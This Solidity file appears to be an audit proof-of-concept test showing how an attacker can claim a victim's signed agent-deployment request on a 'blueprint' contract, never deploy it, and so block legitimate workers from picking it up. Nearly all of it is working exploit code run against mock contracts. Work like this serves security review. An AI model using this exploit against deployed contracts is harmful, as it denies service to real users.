// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L03_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant ATTACKER = address(0xBAD);
    address constant WORKER = address(0x1234);

    function _createOpenRequest(bytes32 pid, string memory prop, string memory url)
        private
        returns (bytes32 req)
    {
        vm.prank(victim);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        victim = vm.addr(VICTIM_PK);
        nft.mint(victim, 1);

        // Before: a legitimate worker can pick up a fresh open request.
        bytes32 pidA = keccak256("projectA");
        bytes32 reqA = _createOpenRequest(pidA, "propA", "urlA");
        bytes memory dataA =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA);
        vm.prank(WORKER);
        bool okBefore = _probe("workerPickup", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker could not pick up before attack");

        // Victim signs a createAgentWithSigWithNFT request with dummy worker.
        bytes32 pidB = keccak256("projectB");
        string memory propB = "propB";
        string memory urlB = "urlB";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pidB, propB, urlB);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Relayer submits the signed request.
        bytes32 reqB = blueprint.createAgentWithSigWithNFT(pidB, propB, address(0), urlB, sig, 1);

        // Attacker claims the request and never deploys.
        vm.prank(ATTACKER);
        bool accepted = blueprint.submitDeploymentRequest(pidB, reqB);
        assertTrue(accepted, "attacker could not claim request");

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, ATTACKER, "attacker is not recorded as worker");

        // After: legitimate worker can no longer pick up the victim's fresh request.
        bytes memory dataB =
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB);
        vm.prank(WORKER);
        bool okAfter = _probe("workerPickup", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker still able to pick up after attack");
    }
}
